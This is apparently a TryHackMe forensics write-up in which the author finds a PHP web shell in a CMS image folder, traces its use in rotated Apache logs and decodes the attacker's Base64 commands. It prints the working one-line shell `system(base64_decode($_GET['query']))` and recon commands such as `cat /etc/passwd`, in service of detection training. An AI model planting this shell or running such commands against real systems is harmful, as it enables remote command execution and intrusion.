# Infinity Shell | TryHackMe Writeup

- **Author:** [n1cebot](https://github.com/n1cebot)
- **Platform:** TryHackMe
- **Difficulty:** Easy
- **OS:** Linux
- **Room:** [Infinity Shell](https://tryhackme.com/room/hfb1infinityshell)
- **Category:** Endpoint Forensics, Log Analysis
- **Tools:** grep, CyberChef

## Scenario

> Cipher's legion of bots has exploited a known vulnerability in our web application, leaving behind a dangerous web shell implant. Investigate the breach and trace the attacker's footsteps!

A short blue team room. The plan was to find the web shell on the server and then use the web server logs to see what the attacker did with it.

## Questions

There's only one question in this room: find the flag (Q1).

## Looking around the web root

I started by going to the web server directory and listing everything in it.

```bash
ubuntu@ip-10-114-153-46:~$ cd /var/www/html
ubuntu@ip-10-114-153-46:/var/www/html$ ls -la
total 24
drwxr-xr-x 3 www-data www-data  4096 Mar  6  2025 .
drwxr-xr-x 3 root     root      4096 Mar  6  2025 ..
drwxr-xr-x 8 www-data www-data  4096 Mar  6  2025 CMSsite-master
-rw-r--r-- 1 www-data www-data 10671 Mar  6  2025 index.html
```

Apart from the default `index.html` there's a `CMSsite-master` directory, which suggests the site runs on a CMS. The scenario mentions a known vulnerability in the web app, and CMSs are a common place for those, so that's where I looked next. Everything here is owned by `www-data`, the user Apache runs as on Ubuntu. So anything run through a web shell here would most likely run as `www-data` too.

Next I listed the CMS directory:

```bash
ubuntu@ip-10-114-153-46:/var/www/html$ ls CMSsite-master/
LICENSE  README.md  admin  category.php  css  fonts  img  includes  index.php  js  php_cms.sql  post.php  register.php  search.php
```

## Finding the web shell

I checked `CMSsite-master/img/` first, because upload folders are a common place to drop a web shell. Right away I found a `.php` file sitting between the images:

```bash
ubuntu@ip-10-114-153-46:/var/www/html$ ls CMSsite-master/img/
'$user_image'                               9400.jpg                                            cms_admin_restrict.JPG
 10067.jpg                                 'BlackBerry 9000521.JPG'                             cms_admin_users1.JPG
 10958.jpg                                 'Chelsea-me 20151215_142015.jpg'                     cms_admin_users2.JPG
 19946.jpg                                  IMG_20160129_145808.jpg                             cms_front.JPG
 22497.jpg                                  IMG_20160214_152546.jpg                             comment.jpg
 2347033459561.jpg                          IMG_20160725_144420.jpg                             images.php
 24-cast-tv-serie-wallpapers-1024x768.jpg   IMG_20160917_152307.jpg                             post_img.jpg
 24195.jpg                                  acer-aspire-blue-computer-wallpapers-1024x768.jpg   post_img2.jpg
 25501.jpg                                  call-of-duty-games-wallpapers.jpg                   vimeo.png
 33070.jpg                                  casino-royale-james-bond-wallpaper.jpg             ''$'\303\242\342\202\254\302\252''+234 803 426 6336'$'\303\242\342\202\254\302\254'' 20151226_180506.jpg'
 36296.jpg                                  cms_admin.JPG                                      ''$'\303\242\342\202\254\302\252''+234 810 956 2045'$'\303\242\342\202\254\302\254'' 20151007_200625.jpg'
 500.JPG                                    cms_admin_categories.JPG
 505.jpg                                    cms_admin_post.JPG
ubuntu@ip-10-114-153-46:/var/www/html$
```

`images.php` is the only PHP file in a folder full of pictures, so I printed it with `cat`:

```bash
ubuntu@ip-10-114-153-46:/var/www/html$ cat CMSsite-master/img/images.php 
<?php system(base64_decode($_GET['query'])); ?>
```

It's a one-line web shell. It takes the `query` parameter from the URL (`$_GET['query']`), decodes it from Base64 (`base64_decode`) and runs it as a system command (`system()`). So the attacker sends commands like `images.php?query=<Base64 command>`. Since the command is in the URL, it should also be in the web server access log.

## Apache logs

Since I knew the file name and the parameter, I searched the Apache logs in `/var/log/apache2/` for requests to the shell. I didn't want to check just `access.log`, so I ran the same `grep` on every access log in the folder:

```bash
ubuntu@ip-10-114-153-46:/var/www/html$ cd /var/log/apache2/
ubuntu@ip-10-114-153-46:/var/log/apache2$ ls
access.log  error.log  error.log.1  other_vhosts_access.log  other_vhosts_access.log.1
ubuntu@ip-10-114-153-46:/var/log/apache2$ grep "images.php?query=" access.log 
ubuntu@ip-10-114-153-46:/var/log/apache2$ grep "images.php?query=" other_vhosts_access.log
ubuntu@ip-10-114-153-46:/var/log/apache2$ grep "images.php?query=" other_vhosts_access.log.1 
ip-10-10-80-94.eu-west-1.compute.internal:80 10.11.93.143 - - [06/Mar/2025:09:50:57 +0000] "GET /CMSsite-master/img/images.php?query=d2hvYW1pCg== HTTP/1.1" 200 212 "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36"
ip-10-10-80-94.eu-west-1.compute.internal:80 10.11.93.143 - - [06/Mar/2025:09:51:11 +0000] "GET /CMSsite-master/img/images.php?query=bHMK HTTP/1.1" 200 660 "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36"
ip-10-10-80-94.eu-west-1.compute.internal:80 10.11.93.143 - - [06/Mar/2025:09:51:20 +0000] "GET /CMSsite-master/img/images.php?query=[REDACTED] HTTP/1.1" 200 229 "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36"
ip-10-10-80-94.eu-west-1.compute.internal:80 10.11.93.143 - - [06/Mar/2025:09:51:28 +0000] "GET /CMSsite-master/img/images.php?query=aWZjb25maWcK HTTP/1.1" 200 203 "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36"
ip-10-10-80-94.eu-west-1.compute.internal:80 10.11.93.143 - - [06/Mar/2025:09:51:40 +0000] "GET /CMSsite-master/img/images.php?query=Y2F0IC9ldGMvcGFzc3dkCg== HTTP/1.1" 200 1546 "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36"
ip-10-10-80-94.eu-west-1.compute.internal:80 10.11.93.143 - - [06/Mar/2025:09:51:47 +0000] "GET /CMSsite-master/img/images.php?query=aWQK HTTP/1.1" 200 258 "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36"
ubuntu@ip-10-114-153-46:/var/log/apache2$
```

`access.log` and `other_vhosts_access.log` - no luck. Turns out everything was in `other_vhosts_access.log.1`. The `.1` file is the older, rotated copy of the log, so the attack was old enough to end up there. If I'd only checked `access.log`, I would have missed it.

There are six requests, all from the same IP (`10.11.93.143`) with the same User-Agent (Chrome on macOS). They all happened in under a minute on 06 Mar 2025 (09:50:57 - 09:51:47 UTC), and each returned a `200` status code.

## Decoding the commands

I copied the six `query` values in order into CyberChef, one per line, and decoded them with the From Base64 recipe.

![CyberChef decoding the Base64 commands from the access log](images/cyberchef-from-base64-commands.png)

Decoded commands:

```
whoami
ls
echo '[REDACTED]'
ifconfig
cat /etc/passwd
id
```

Most of it is basic recon: `whoami`, `id`, `ls`, `ifconfig` and `cat /etc/passwd`. The third command stands out. It's an `echo`, and the string it prints is the flag: `[REDACTED]` (Q1).

## Timeline

All times are UTC, 06 Mar 2025:

- before 09:50:57 - `images.php` is already in `CMSsite-master/img/`
- 09:50:57 - `whoami`
- 09:51:11 - `ls`
- 09:51:20 - `echo` with the flag
- 09:51:28 - `ifconfig`
- 09:51:40 - `cat /etc/passwd`
- 09:51:47 - `id`

## Lessons learned

- Upload folders like `img/` are a good first place to look for a web shell. A single `.php` file between images stands out right away.
- Reading the shell's code helped a lot, because it basically told me to go check the logs.
- Check all the logs in the folder, including the rotated ones (`.1`). Here `access.log` had nothing and everything was in `other_vhosts_access.log.1`.
- The room only asks for the flag, so I didn't look into how the shell got onto the server. In a real incident that would be the next question. I'd start with the file's timestamps and look for upload requests in the logs before the first shell request.
